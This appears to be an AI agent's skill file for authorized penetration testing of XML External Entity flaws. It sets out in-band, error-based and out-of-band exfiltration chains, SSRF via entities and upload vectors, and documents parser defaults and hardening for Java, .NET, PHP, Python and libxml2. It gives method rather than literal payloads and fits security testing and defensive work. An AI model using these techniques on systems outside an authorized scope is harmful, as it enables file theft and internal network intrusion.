---
name: offensive-xxe
description: Test XML parsers for external entity injection, blind and out-of-band exfiltration, and parser hardening gaps on authorized targets.
---
# XML External Entity

Probe XML, SOAP, SVG, and document-upload parsers for XXE, then prove impact safely with in-band, error-based, and out-of-band techniques.

## Overview
**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

XML External Entity (XXE) injection occurs when an application parses
XML input with a parser that resolves external entities defined in a
Document Type Definition (DTD). The attacker controls part or all of
the XML document and uses a `SYSTEM` entity to make the server-side
parser fetch a local file, an internal URL, or an attacker-controlled
resource.

The core problem is parser configuration, not XML itself. A hardened
parser rejects DTDs entirely, or at minimum disables external general
entities, external parameter entities, and network access during
parsing. A vulnerable parser does the opposite by default, which is
still common in older Java, PHP, .NET, and Python stacks and in
libraries that wrap them.

XXE matters because its impact spans several categories at once:

- Local file disclosure, when the parsed result is reflected or stored.
- Server-side request forgery (SSRF), when the parser fetches an
  internal URL supplied by the entity.
- Blind data exfiltration, when no output is returned but the parser
  can be made to encode data into an outbound request.
- Denial of service, through entity expansion - noted here only as a
  risk to avoid triggering, never as a technique to deploy.
- Authentication and network boundary bypass, when the parser runs
  with higher network privilege than the web request itself.

This skill works at proof-of-concept level. The goal is to prove that
the parser resolved an external entity under attacker control, and -
where authorized - to retrieve a single benign marker or a known
non-sensitive file, not to harvest credentials, keys, or bulk data.

Three response patterns shape every XXE engagement:

| Pattern | Output visible? | Primary proof method |
|---|---|---|
| In-band (reflected) | Yes, entity value appears in response | Entity resolves to a controlled string |
| Stored / second-order | Later, in another view or export | Entity resolves when a second feature parses it |
| Blind | No direct output | Error messages or out-of-band interaction |

> **The principle:** Treat blind as the default assumption. Most real parsers do not echo the parsed document back, so a test plan that only checks reflection will miss most vulnerable instances.

## When to use

Use this skill when any of the following are in scope:

- An endpoint accepts `application/xml`, `text/xml`, or SOAP envelopes.
- A file upload accepts SVG, DOCX, XLSX, PPTX, ODF, EPUB, KML, GPX,
  RSS, Atom, SAML assertions, or other ZIP-or-text formats that embed
  XML parts.
- A parameter, header, or JSON field is converted server-side into XML
  before processing (for example, an XML export, import, or signing
  step).
- An API accepts XML after content-type switching: the same endpoint
  behaves differently when the request body is re-sent as XML.
- A legacy integration, webhook receiver, or federation endpoint
  (SAML SSO, WS-Security, XML-RPC) parses attacker-influenced XML.
- Source review or configuration review shows DTD processing, entity
  resolution, or an XML parser whose defaults are unknown.

Do not use this skill when:

- The target accepts no XML in any form and no upload format embeds
  XML - confirm this first instead of assuming it.
- The only XML surface belongs to a third party outside the written
  scope, even if the in-scope application embeds or proxies it.
- The test window forbids outbound callbacks and no in-band or
  error-based channel is available; record the limitation instead of
  improvising an unauthorized callback destination.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Before any active step, record all of the following:

- Target: hostnames, endpoints, upload features, and parser locations
  in scope, named individually.
- Scope: which file paths, internal services, and callback domains may
  be touched during proof, and which are explicitly excluded.
- Permission: the written authorization, its owner, its expiry, and
  the permitted testing window.
- Callback infrastructure: the out-of-band domain or collaborator
  server you are permitted to use, and who operates it.
- Data limits: the single marker file or benign value agreed as proof;
  no credential stores, private keys, or production secrets.
- Stop conditions: parser instability, repeated 5xx responses, signs
  of entity-expansion resource strain, or any effect on other tenants.

Rules that apply throughout:

- Authorized use only. No payload is sent before the gate above is
  recorded and complete.
- Prove resolution with a unique, self-generated marker first. Only
  escalate to a file read after the marker proves control, and only
  to the file agreed in scope.
- Never deploy entity-expansion or recursive-entity payloads. Their
  only effect is resource exhaustion, which is destructive.
- Never use an out-of-band payload to pull data from a system or
  network segment that the scope does not name.
- If a payload unexpectedly returns sensitive material, stop, do not
  repeat it, preserve the evidence securely, and report immediately.

## Workflow

```mermaid
flowchart TD
    A["1 · Inventory XML surfaces"] --> B["2 · Establish a benign baseline"] --> C["3 · Test DTD acceptance"] --> D["4 · Test external entity resolution (in-band)"] --> E["5 · Test local file access (scoped proof only)"] --> F["6 · Test blind channels"] --> G["7 · Test parser-adjacent surfaces"] --> H["8 · Characterize impact and stop"] --> I["9 · Report and retest"]
```

1. Phase 1 - Inventory XML surfaces.
   - List every endpoint, upload, import, webhook, and federation flow
     that may parse XML, including indirect and second-order ones.
   - Record content types accepted, size limits, and authentication
     required for each surface.
   - Note file formats that are containers (OOXML, ODF, EPUB) and the
     XML parts inside them.

2. Phase 2 - Establish a benign baseline.
   - Send a well-formed XML document with no DTD and confirm the
     normal success response, status code, and timing.
   - Send a malformed document and record the error format; verbose
     parser errors are themselves a test channel later.
   - Repeat the baseline authenticated and unauthenticated if both
     states are in scope.

3. Phase 3 - Test DTD acceptance.
   - Send an internal DTD subset defining a harmless internal entity
     and reference it in an element the application processes.
   - If the entity value appears in output, storage, or a downstream
     export, DTD processing is enabled.
   - If it does not appear, do not conclude safety; move to blind
     techniques, because resolution may still occur silently.

4. Phase 4 - Test external entity resolution (in-band).
   - Define an external entity pointing at a URL on your permitted
     callback infrastructure serving a unique marker string.
   - Reference the entity and check both the application response and
     the callback log.
   - A callback hit alone proves the parser made the request; a marker
     in the response proves in-band disclosure is possible.

5. Phase 5 - Test local file access (scoped proof only).
   - Only if authorized, define an external entity for the single
     agreed benign file (for example a test file planted by the owner,
     or a well-known non-sensitive system file named in scope).
   - Confirm disclosure in the response, an error, or a stored view.
   - Do not chain this into credential files, configuration secrets,
     or environment dumps; one file is the proof.

6. Phase 6 - Test blind channels.
   - If no output returns, use error-based payloads that fold the
     target value into a parser error message.
   - If errors are suppressed, use out-of-band parameter-entity
     payloads that encode a value into a callback URL.
   - Change one variable at a time so a positive signal is attributable
     to a specific technique.

7. Phase 7 - Test parser-adjacent surfaces.
   - Repeat the key tests through uploads (SVG, OOXML parts), SAML or
     SOAP flows, and any XML import that runs asynchronously.
   - Check second-order parsing: a document accepted by one feature
     may only be parsed when exported, converted, or previewed.
   - Record which surface resolved the entity, not just that one did.

8. Phase 8 - Characterize impact and stop.
   - Classify the result: in-band file disclosure, blind exfiltration,
     SSRF-only, error-based disclosure, or no resolution.
   - Note the parser identity and version if errors or behaviour reveal
     it, because hardening advice differs per parser.
   - Stop active testing once proof is captured; do not enumerate the
     filesystem or internal network further.

9. Phase 9 - Report and retest.
   - Write the finding in Evidence -> Finding -> Path format.
   - Include the exact payload class, the surface, and the observed
     signal for each claim.
   - After a fix, retest the same payloads: a correct fix rejects the
     DTD or disables external resolution on every surface, not one.

## Techniques

### In-band external entity resolution

The simplest case: the application returns the parsed value.

| Variant | Condition | Signal | Edge case |
|---|---|---|---|
| Basic file entity | Parser allows external general entities | File content in response | Content with XML metacharacters may break output |
| HTTP entity to marker URL | Parser allows network access | Marker string in response | Egress proxy may rewrite or block the fetch |
| Entity in element text | Field is echoed in a view or export | Marker appears on render | Value may be escaped on output but stored raw |
| Entity in attribute value | Parser expands entities in attributes | Behaviour or error changes | Attribute entities have stricter grammar rules |
| Repeated reference | Entity referenced several times | Value appears multiple times | Some parsers expand only the first reference |

Notes:

- A response that escapes the value still proves resolution if the
  escaped content is the fetched content.
- Distinguish parser fetching from application fetching: a preview or
  thumbnail feature may fetch URLs for unrelated reasons.

### Internal entities and DTD acceptance probes

Before attempting external resolution, establish whether DTDs and
internal entities are processed at all.

| Probe | Purpose | Interpretation |
|---|---|---|
| Internal entity, echoed field | Tests basic DTD support | Expansion means DTDs are on |
| Internal entity, non-echoed field | Tests silent processing | Use error or timing side effects |
| DTD with unused entity definition | Tests parse tolerance | Rejection hints DTDs are blocked |
| DOCTYPE without entities | Tests DOCTYPE filtering | Some filters block only SYSTEM keyword |
| Entity in a comment-adjacent field | Tests field selection | Only some fields reach the parser raw |


### Blind XXE - error-based extraction

When output is not returned, parser errors can carry the data.

| Variant | Condition | Signal | Limitation |
|---|---|---|---|
| File path in error | Parser reports the failing URI | Error names internal paths | Errors may be generic in production |
| Content folded into entity name | Parser errors on invalid URI built from file content | Error text contains file content | One short line per request typically |
| Parameter entity error chain | External DTD triggers a deliberate error | Error leaks the evaluated value | Requires external DTD loading |
| Malformed-XML differential | Valid vs invalid entity references | Distinct error codes or messages | Needs a stable baseline from Phase 2 |

Error-based work is slow and noisy. Use it to prove the channel with
one short, agreed value, then stop; do not script bulk extraction.

### Blind XXE - out-of-band (OOB) exfiltration

The core blind technique. An external DTD hosted on permitted callback
infrastructure defines parameter entities that read a value and then
build a URL containing it, which the parser requests.

How the chain works, conceptually:

1. The submitted XML declares an external parameter entity pointing
   at the attacker-hosted DTD.
2. The parser fetches and evaluates that DTD.
3. Inside the DTD, a parameter entity reads the target file or value.
4. A second parameter entity constructs a callback URL embedding the
   value (URL-encoded).
5. A third entity forces the parser to request that URL, delivering
   the value to the callback log.

| Variant | Data carried | Condition | Signal |
|---|---|---|---|
| Direct GET exfiltration | Short single-line value in URL path or query | Parser allows external DTD + network | Callback log shows encoded value |
| DNS-only exfiltration | Short value as a subdomain label | Only DNS egress allowed | DNS query log shows the label |
| Error-plus-OOB hybrid | Value in a failing callback URL | HTTP blocked, errors logged server-side | Server error names the URL |
| Multi-request chunking | Longer value split across callbacks | Value exceeds URL limits | Ordered callback sequence |
| Internal-host OOB | No data; proves SSRF reachability | Parser can reach an internal marker host | Internal marker records the hit |

OOB discipline:

- Host the external DTD only on infrastructure named in the scope
  gate, over a scheme the parser supports (usually HTTP).
- Give every test a unique token in the DTD URL so callback hits map
  to exactly one payload and one target surface.
- Expect partial evaluation: some parsers fetch the DTD but refuse to
  expand nested parameter entities inside declarations; a DTD fetch
  with no exfiltration callback still proves external resolution.
- URL-encode aggressively; spaces, slashes, and newlines in file
  content break naive URL construction and are the most common cause
  of false negatives.
- Multi-line files rarely survive a single URL. Proof with the first
  line or an agreed marker is sufficient; bulk extraction is out of
  scope for a proof-of-concept engagement.

### Parameter entities vs general entities

Understanding the two entity kinds explains most parser differences.

| Property | General entity (`%` absent) | Parameter entity (`%` present) |
|---|---|---|
| Declared in | DTD | DTD |
| Referenced in | Document content | DTD itself |
| Typical use in XXE | In-band file disclosure | Blind and OOB chains |
| Parser restrictions | Often blocked first | Sometimes left enabled alone |
| External DTD needed | No | Usually, for blind chains |

A parser that blocks external general entities but still loads
external DTDs and evaluates parameter entities remains exploitable
blind. Test both families independently and report them separately.

### Local and internal DTD reuse

Some parsers can be influenced by DTD files already present on the
host or inside installed libraries. This is an advanced, parser-
specific family and is only relevant where the scope permits it.

| Variant | Idea | When it applies |
|---|---|---|
| Local DTD redefinition | Redefine an entity from a known local DTD file | Certain Java and document parsers |
| Internal subset override | Internal subset redefines external DTD entities | Parsers that merge subsets permissively |
| Library DTD inclusion | Trigger a bundled schema or catalog file | Document and office-format parsers |

Treat any success here as parser-specific: record the exact parser,
version, and local file involved, because the result does not
generalize to other stacks.

### XXE through file uploads and embedded XML

Many real XXE findings arrive through files, not raw XML bodies.

| Format | XML part to test | Typical processing moment |
|---|---|---|
| SVG | The SVG document itself | Render, thumbnail, or avatar processing |
| DOCX / XLSX / PPTX | `document.xml` and sibling parts inside the ZIP | Import, preview, conversion |
| ODF | `content.xml` inside the container | Import or indexing |
| EPUB | OPF and XHTML content documents | Ingestion or preview |
| KML / GPX | The uploaded file itself | Map import or track processing |
| RSS / Atom import | The fetched or pasted feed | Feed refresh, often asynchronous |
| SAML assertion | The assertion XML | SSO login, often before authentication |
| SOAP attachment flows | Envelope and referenced parts | Service invocation |

Upload-specific checks:

- Test whether the file is parsed on upload, on preview, on download
  conversion, or on a scheduled job; the vulnerable moment may be
  hours after upload and invisible in the upload response.
- Use your callback log as the primary detector for asynchronous
  parsing; the absence of an immediate response change proves nothing.
- A format that is validated by extension but parsed by content can
  sometimes be reached by renaming; record exactly what was accepted.
- For ZIP-based formats, keep every other part valid and change only
  the one XML part under test, so a rejection is attributable.

### XXE as SSRF

An external entity is a server-side request chosen by the attacker.

| Target class | Proof approach | Caution |
|---|---|---|
| Callback host (external) | Unique-token URL | Proves egress only |
| Internal marker host in scope | URL to an agreed internal listener | Proves internal reachability |
| Cloud metadata endpoint | Do not fetch by default | Only if explicitly authorized; high sensitivity |
| Internal application ports | Response or timing differences | Port probing drifts out of scope fast |
| File protocol handlers | Agreed test file only | Handler support varies by parser and OS |

Report SSRF-via-XXE by what was proven reachable, not by what might
be reachable. One marker hit is proof; a port sweep is a different
engagement.

### Content-type and parser-switching tricks

Applications sometimes parse XML only under specific conditions.

| Trick | Why it works |
|---|---|
| Re-send a JSON endpoint's body as XML with an XML content type | Framework content negotiation switches parsers |
| Add an XML declaration to a plain-text field | Downstream converter builds XML from the value |
| Submit XML to a form field documented as text | Export or signing step re-parses it as XML |
| Charset variation in the XML declaration | Filter and parser disagree on encoding |
| BOM or whitespace before the declaration | Naive filters miss the document start |

Each variation must stay within the recorded scope; a parser reached
through an undocumented route is still an in-scope finding only if
the host and feature are in scope.

### Denial-of-service risk (avoidance only)

Entity expansion attacks (recursive or exponential entity definitions)
can exhaust parser memory and CPU. This skill does not use them.

- Never send recursive entity definitions or large-entity payloads.
- If a normal test payload causes visible slowdown, stop that line of
  testing and note the parser's apparent lack of expansion limits as
  a configuration observation, without reproducing the effect.
- A parser with no entity-expansion limit can be reported from vendor
  documentation or configuration review instead of live proof.

## Tooling

> [!TIP]
> Use ordinary, realistic tooling; no specialized local setup is assumed.

- Terminal: `curl` for hand-built XML requests with explicit content
  types, headers, and raw bodies; a text editor for payload files.
- Browser: the application's own upload, import, preview, and export
  flows for second-order and stored cases; developer tools to inspect
  requests and responses.
- Burp Suite via Burp MCP: intercept and replay XML requests, mutate
  one field at a time, use Repeater for payload variants, and use a
  Collaborator-style out-of-band listener for DNS and HTTP callbacks
  where available.
- Out-of-band infrastructure: a domain and lightweight HTTP/DNS
  listener you control and are authorized to use, logging timestamp,
  source, full path, and query for every hit.
- Archive tools: a ZIP utility to inspect and rebuild OOXML, ODF, and
  EPUB containers, changing one XML part at a time.
- Local parser lab: a small local test harness in the language under
  review, used to check how a specific library behaves with a payload
  before sending it to the target.
- Notes and evidence store: one case file per target recording the
  scope gate, payloads sent, callback tokens, and responses.

Tooling rules:

- Prefer replaying a captured legitimate request over constructing
  one from scratch; real requests carry the headers parsers key on.
- Keep a payload-to-token map; an unattributed callback hit is not
  evidence.
- Do not install target-side agents or leave hosted DTDs reachable
  after the test window closes.

## Evidence & reporting

Report every result in Evidence -> Finding -> Path format.

Evidence (raw, attributable):

- The exact request (method, path, content type, payload class) and
  the surface it was sent to.
- The response status, relevant body excerpt, or error message.
- The callback log entry: timestamp, token, source, and the full
  requested URL or DNS label.
- The baseline response for the same surface without the payload.
- For uploads: the file format, the part changed, and when parsing
  was observed.

Finding (interpretation):

- Which entity family resolved (general, parameter, external DTD).
- Which channel carried data: in-band, error, HTTP OOB, or DNS OOB.
- The classification: file disclosure, blind exfiltration, SSRF-only,
  or resolution without disclosure.
- The parser and configuration facts actually observed, separated
  from inferences about the wider stack.

Path (how the result was reached and what follows):

- The sequence from surface discovery to proof, step by step.
- The business-relevant impact, stated at the level proven.
- The remediation pointer (see Defence notes) and the retest payloads
  that should fail after the fix.

Severity guidance:

- In-band disclosure of readable files is typically high.
- Blind OOB exfiltration is typically high, because data leaves
  despite the lack of a visible response.
- SSRF-only resolution is rated by the reachability proven.
- DTD acceptance with no external resolution is informational to low,
  reported as hardening debt.

> [!WARNING]
> Never inflate: a callback hit proves a request was made; it does not by itself prove file content was readable unless content arrived.

## Defence notes

For the report's remediation section and for retest criteria:

- Disable DTDs entirely where the format allows it; this is the
  strongest fix and removes the whole class.
- Where DTDs are required, disable external general entities,
  external parameter entities, and external DTD loading, and block
  network access during parsing.
- Configure each parser explicitly; safe behaviour is a per-library
  setting in Java, PHP, .NET, Python, and JavaScript stacks, and
  defaults differ by version.
- Set entity-expansion and document-size limits as a backstop, not as
  the primary control.
- Validate uploaded containers by parsing every embedded XML part
  with the same hardened configuration, not just the outer file.
- Prefer a maintained parser and data format (for example JSON) where
  XML features are not genuinely needed.
- Log and alert on DOCTYPE declarations in inbound XML where the
  business format never uses them.
- Retest must cover every surface in the inventory, including
  asynchronous and second-order parsers, not only the reported one.

## Common mistakes

- Testing only for reflected output and declaring blind surfaces safe.
- Concluding a parser is safe because one field escaped the payload,
  while another field or an upload reaches the parser raw.
- Using a shared or reused callback token, making hits unattributable.
- Claiming file disclosure from a callback hit that carried no file
  content.
- Sending entity-expansion payloads to "check limits" and degrading
  a shared service.
- Reading beyond the agreed proof file once disclosure is confirmed.
- Probing internal ports or metadata endpoints that the scope never
  named, on the strength of an SSRF signal.
- Forgetting asynchronous parsing: closing the case before scheduled
  import or conversion jobs have run.
- Testing only the raw XML endpoint and missing SVG, OOXML, SAML, and
  feed-import surfaces.
- Reporting the payload that worked without the baseline, the token
  map, or the surface it was sent to.
- Treating a keyword filter bypass as the finding, instead of the
  underlying enabled external resolution that made it possible.
- Leaving a hosted external DTD online after the engagement ends.

## Parser-by-parser behaviour and defaults

XXE is never a property of "XML" in the abstract. It is a property of
one parser, in one version, with one configuration. The tables below
record established, publicly documented behaviour. Use them to predict
which test matters on a stack, and to write remediation that names an
exact property instead of saying "disable XXE".

A general rule applies across every stack below:

- Internal (non-external) entities are almost always expanded when
  DTD processing is enabled. Blocking only the word `SYSTEM` does not
  stop internal-entity expansion.
- External general entities and external parameter entities are
  separate switches on most parsers. A parser can block one family
  and still resolve the other.
- Loading an external DTD subset is a third, separate behaviour.
  Blind XXE usually needs it even when in-band file disclosure is
  already blocked.
- Network access during parsing is a fourth behaviour. Some parsers
  resolve `file:` entities but refuse `http:` entities, or the
  reverse, depending on the resolver and the runtime sandbox.

### Java: JAXP, DOM, SAX, StAX, JAXB, and related APIs

Java has the widest XXE surface because several distinct APIs parse
XML, each with its own factory and its own feature names.

| Java API | Typical entry point | DTD handling by default | Notes for testing |
|---|---|---|---|
| DOM via JAXP | `DocumentBuilderFactory.newInstance()` | DTDs processed; external entities depend on factory features | The factory is not hardened until the application sets features explicitly |
| SAX via JAXP | `SAXParserFactory.newInstance()` | DTDs processed; external entity features are parser features | Feature names are set on the parser or factory, not on the input |
| SAX directly | `XMLReader` from `XMLReaderFactory` / `SAXParser` | Same SAX feature model | Record which reader implementation is underneath |
| StAX | `XMLInputFactory.newInstance()` | DTD support is on by default; external entity support is implementation-dependent | `SUPPORT_DTD` and `IS_SUPPORTING_EXTERNAL_ENTITIES` are the controlling properties |
| JAXB | `Unmarshaller` | Historically parsed through an underlying XML reader | Secure the reader / factory feeding the unmarshaller, not only the unmarshaller itself |
| XPath / Transformer | `XPathFactory`, `TransformerFactory` | Can process stylesheets and document functions that fetch external resources | `FEATURE_SECURE_PROCESSING` and access restrictions apply separately here |
| Schema validation | `SchemaFactory`, `Validator` | Schema and DTD access can fetch external resources | `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` are JAXP properties |
| `XMLDecoder` | `java.beans.XMLDecoder` | Not an XML parser in the DTD sense; it instantiates Java beans | Treat as a separate deserialisation risk, not as XXE |

The three SAX / Xerces feature URIs that recur in Java findings are:

| Feature URI | Controls | Secure value |
|---|---|---|
| `http://apache.org/xml/features/disallow-doctype-decl` | Whether a `DOCTYPE` declaration is allowed at all | `true` where DTDs are not required |
| `http://xml.org/sax/features/external-general-entities` | External general entities in document content | `false` |
| `http://xml.org/sax/features/external-parameter-entities` | External parameter entities in the DTD | `false` |
| `http://apache.org/xml/features/nonvalidating/load-external-dtd` | Loading an external DTD subset when not validating | `false` |

Additional JAXP controls that matter in a review:

| Control | Where set | Effect |
|---|---|---|
| `DocumentBuilderFactory.setXIncludeAware(true)` | DOM factory | Enables XInclude processing; leave disabled unless XInclude is required, because an include can reference an external resource |
| `DocumentBuilderFactory.setExpandEntityReferences(false)` | DOM factory | Stops entity reference nodes being expanded into the DOM tree; useful as a layer, not a substitute for blocking external entities |
| `XMLConstants.FEATURE_SECURE_PROCESSING` | Several JAXP factories | Enables JAXP limits and, on transformer / schema factories, restricts external access protocols |
| `XMLConstants.ACCESS_EXTERNAL_DTD` | Schema / validator / transformer factories | Protocol allow-list for external DTD access; an empty string denies all protocols |
| `XMLConstants.ACCESS_EXTERNAL_SCHEMA` | Schema factories | Protocol allow-list for external schema access; an empty string denies all protocols |
| `XMLConstants.ACCESS_EXTERNAL_STYLESHEET` | Transformer factory | Protocol allow-list for external stylesheet access |

JAXP also defines processing limits that are relevant to expansion
risk rather than to external resolution itself:

| JAXP limit property | Meaning |
|---|---|
| `jdk.xml.entityExpansionLimit` | Maximum number of entity expansions in a document |
| `jdk.xml.totalEntitySizeLimit` | Maximum total size of all expanded entities |
| `jdk.xml.maxXMLNameLimit` | Maximum length of an XML name |
| `jdk.xml.entityReplacementLimit` | Maximum total size of entity replacements |
| `jdk.xml.maxElementDepth` | Maximum element nesting depth where supported |
| `jdk.xml.resetSymbolTable` | Symbol-table behaviour, unrelated to XXE resolution |

A Java finding should therefore name: the API, the factory, which of
the features above were unset or set insecurely, and whether the
proof used a general entity, a parameter entity, or an external DTD.
"Java is vulnerable to XXE" without those four facts is not a
complete finding.

### .NET: XmlDocument, XmlReader, and version differences

.NET behaviour changed materially between .NET Framework and modern
.NET (formerly .NET Core). Recording the target framework version is
essential; advice that is correct for one is wrong for the other.

| API / setting | .NET Framework behaviour | Modern .NET (.NET Core / .NET 5+) behaviour |
|---|---|---|
| `XmlReader.Create` with default `XmlReaderSettings` | `DtdProcessing` defaults to `Prohibit` | Same: `DtdProcessing.Prohibit` by default |
| `XmlReaderSettings.DtdProcessing.Parse` | DTDs are parsed and entities can be processed | Same when explicitly selected |
| `XmlReaderSettings.DtdProcessing.Ignore` | DOCTYPE is present but its entities are not processed | Same when explicitly selected |
| `XmlReaderSettings.XmlResolver` | When DTD processing is enabled, a resolver may be needed for external entities | Defaults to `null` for `XmlReader.Create`; external resources are not resolved unless a resolver is supplied |
| `XmlDocument.Load` / `LoadXml` | In older Framework versions `XmlDocument.XmlResolver` defaulted to a fully privileged `XmlUrlResolver`, so external entities could be resolved | `XmlDocument.XmlResolver` defaults to `null`, so external entities are not resolved by default |
| `XmlTextReader` (legacy) | No `DtdProcessing` property in the modern sense; its `ProhibitDtd` property defaults to `false` in .NET Framework, and its resolver historically defaulted to `XmlUrlResolver` | Retained for compatibility; new code is expected to use `XmlReader.Create` |
| `XDocument` / `XElement` (LINQ to XML) | Built on `XmlReader`; default reader settings apply when loading | Same model: the underlying reader settings decide DTD behaviour |
| `XmlSerializer` | Uses its own reader path | Does not itself give the caller the same DTD switches; the risk depends on any pre-parsing step |

Practical consequences for testing .NET targets:

| Observation | Likely explanation | Next check |
|---|---|---|
| DOCTYPE is rejected outright | `DtdProcessing.Prohibit` is in effect, explicitly or by `XmlReader` default | Try a surface that does not use `XmlReader.Create` |
| DOCTYPE is accepted but the entity never expands | `DtdProcessing.Ignore`, or no resolver is set | Check whether an error or a second parser still processes the DTD |
| File entity expands on an old service only | Legacy `XmlTextReader` or an old `XmlDocument` resolver default | Record the framework version in the finding |
| Entity expands after a code change that "only added validation" | A schema or DTD validation step introduced a resolver | Test the validation endpoint separately |
| SVG or RSS import behaves differently from the main API | A different library or reader setting is used for that feature | Inventory per-feature, not per-application |

The secure .NET posture is short to state:

- Prefer `XmlReader.Create` with default settings, which prohibit
  DTD processing.
- If a DTD is genuinely required, set `DtdProcessing.Parse` only on
  that reader, keep `XmlResolver` as `null`, and set
  `MaxCharactersFromEntities` to a small, deliberate value.
- Never assign `XmlUrlResolver` to a document or reader that handles
  untrusted input unless the external fetch itself is the feature.
- Audit legacy `XmlTextReader` use separately; its defaults are the
  historical source of many .NET XXE findings.

### PHP: libxml, DOMDocument, SimpleXML, and XMLReader

PHP's XML extensions sit on libxml2. Their XXE behaviour therefore
follows libxml2, plus one PHP-level function whose role changed in
PHP 8.

| PHP API | Parser underneath | External entity behaviour |
|---|---|---|
| `DOMDocument::loadXML` / `load` | libxml2 DOM | Controlled by the load flags passed and by libxml global state |
| `simplexml_load_string` / `simplexml_load_file` | libxml2 via SimpleXML | Same libxml controls; flags can be passed to the loader |
| `XMLReader` | libxml2 pull parser | External entity handling follows libxml settings and the reader's own properties |
| `XMLParser` (expat-based) | Expat, not libxml2 | Expat does not resolve external parameter entities in the same way; a separate handler must be set for external entities |

Key PHP facts that are often misstated:

| Fact | Detail |
|---|---|
| `libxml_disable_entity_loader()` | In PHP versions before 8.0 this function disabled external entity loading for all libxml-based extensions when passed `true` |
| PHP 8.0 change | From PHP 8.0, external entity loading is disabled by default in libxml2-based extensions and `libxml_disable_entity_loader()` has no effect; it was deprecated because the protection became the default |
| `LIBXML_NONET` | Load flag that forbids network access during parsing; a file entity may still be attempted while an HTTP entity is blocked |
| `LIBXML_NOENT` | Load flag that requests entity substitution / expansion; passing it on untrusted input works against hardening |
| `LIBXML_DTDLOAD` | Load flag that requests loading of an external DTD subset; relevant to blind XXE |
| `LIBXML_NOERROR` / `LIBXML_NOWARNING` | Only suppress error output; they do not change entity resolution and can hide the error channel a tester relies on |
| `libxml_use_internal_errors(true)` | Diverts parser errors into `libxml_get_errors()` instead of emitting them; changes error-based detection, not resolution |

Testing notes for PHP targets:

- A PHP target on PHP 8 or later that still resolves an external
  entity usually does so because application code explicitly enabled
  expansion (for example by passing `LIBXML_NOENT`), because a
  non-libxml parser is in use, or because a wrapper library changed
  the flags.
- A target on PHP 7 or earlier must be checked for whether
  `libxml_disable_entity_loader(true)` was ever called, and whether
  it was called before the parse rather than after it.
- Record the exact load call and its flags when source is available;
  in PHP the flags argument is often the whole finding.

### Python: ElementTree, lxml, minidom, SAX, and defusedxml

Python's standard library and its common third-party parsers differ
sharply. "Python parses XML" says almost nothing about XXE risk.

| Python parser | External entity behaviour | DTD behaviour |
|---|---|---|
| `xml.etree.ElementTree` (`ET.fromstring` / `ET.parse`) | Does not resolve external entities; an external entity reference is not fetched from disk or network | Internal entities defined in an internal DTD subset are expanded by the underlying expat-based parser; undefined or external entities raise or are skipped rather than fetched |
| `xml.dom.minidom` | Built on expat by default; external entities are not fetched unless a different parser is supplied | DTD handling follows the underlying parser |
| `xml.sax` | Depends on the SAX driver; expat is the common default and does not fetch external entities unless an external-entity resolver is installed | Feature flags on the reader control external entity handling where the driver supports them |
| `lxml.etree` | Can resolve external entities and load external DTDs when configured to; see the parser flags below | Full DTD support, including validation, when requested |
| `defusedxml` | A hardening wrapper, not a parser: its ElementTree, minidom, SAX, lxml, and other modules raise `EntitiesForbidden` / `ExternalReferenceForbidden` for the constructs they forbid | DTDs, entities, and external references are forbidden or limited according to the module used |
| `xmlrpc` (standard library) | Historically affected by entity-expansion and DTD issues through its underlying parsers | `defusedxml` documents XML-RPC as a surface to protect |

lxml deserves its own table because it is the Python parser most
often involved in real XXE findings. Its `etree.XMLParser` defaults
are documented and verifiable:

| lxml `XMLParser` option | Documented default | Security meaning |
|---|---|---|
| `resolve_entities` | `True` | Internal entities are resolved into the tree; set to `False` to keep entity references unresolved |
| `load_dtd` | `False` | An external DTD subset is not loaded unless requested |
| `no_network` | `True` | Network access while parsing is blocked by default; local file access is a separate question |
| `dtd_validation` | `False` | Validation against a DTD is off unless requested |
| `huge_tree` | `False` | libxml2's protective limits on very large / deep trees stay in place |
| `recover` | `False` | Broken documents are rejected rather than repaired |
| `collect_ids` | `True` | ID collection, unrelated to entity resolution |

Consequences that follow directly from those defaults:

- A default lxml parser can still expand an internal entity and can
  still read a local file entity in some configurations, while
  refusing an HTTP entity because `no_network` is on. Test `file:`
  and `http:` separately before concluding anything.
- Setting `resolve_entities=False`, `load_dtd=False`, and keeping
  `no_network=True` is the usual lxml hardening combination for
  untrusted input, together with rejecting DOCTYPE where possible.
- `defusedxml` exists precisely because the safe configuration is
  easy to get wrong; where a codebase already imports it, check that
  every parse call actually goes through the defused module and that
  no later code re-parses the same input with a raw parser.

### libxml2 as a shared foundation

libxml2 underlies PHP's main XML extensions, Python's lxml, Ruby's
Nokogiri, many C/C++ tools, and a large share of Linux XML utilities.
Its parser options explain behaviour that recurs across languages.

| libxml2 parse option | Meaning |
|---|---|
| `XML_PARSE_NOENT` | Substitute entities (expand them) |
| `XML_PARSE_DTDLOAD` | Load an external DTD subset |
| `XML_PARSE_DTDVALID` | Validate against the DTD during parsing |
| `XML_PARSE_NONET` | Do not allow network access |
| `XML_PARSE_NO_XXE` (newer libxml2) | Disable XXE processing where the library version provides this option |
| `XML_PARSE_HUGE` | Relax libxml2's internal limits on large documents; dangerous on untrusted input |
| `XML_PARSE_NOBLANKS` | Strip blank text nodes; unrelated to entity resolution |

libxml2 command-line behaviour is a useful local reference point:
`xmllint --nonet` refuses network access, and `xmllint --noent`
explicitly asks for entity substitution. When a wrapper library is
involved, the finding is usually that the wrapper passed the
equivalent of `NOENT` or `DTDLOAD`, or cleared the equivalent of
`NONET`, on untrusted input.

| Wrapper | libxml2 binding | Typical XXE-relevant default to verify |
|---|---|---|
| Nokogiri (Ruby) | libxml2 | Whether parse options enable entity substitution or external DTD loading, and whether network is blocked |
| PHP DOM / SimpleXML | libxml2 | Load flags, as covered in the PHP table above |
| lxml (Python) | libxml2 | The `XMLParser` options in the lxml table above |
| `xmllint` / `xmlstarlet` (tools) | libxml2 | Command-line flags chosen by whoever invokes the tool |

### Other stacks worth naming in an inventory

| Stack / parser | Note |
|---|---|
| Go `encoding/xml` | Does not process DTDs or external entities; it is not an XXE vector by itself, but a Go service may shell out to, or sit behind, another parser that is |
| Rust `roxmltree` | Explicitly does not support DTD entity expansion; other Rust XML crates differ, so name the crate in a finding |
| Node.js libraries | There is no XML parser in the Node core library; risk depends entirely on the chosen package and whether it wraps libxml2 or implements DTD handling itself |
| Perl `XML::LibXML` | libxml2 binding; the same libxml2 options apply |
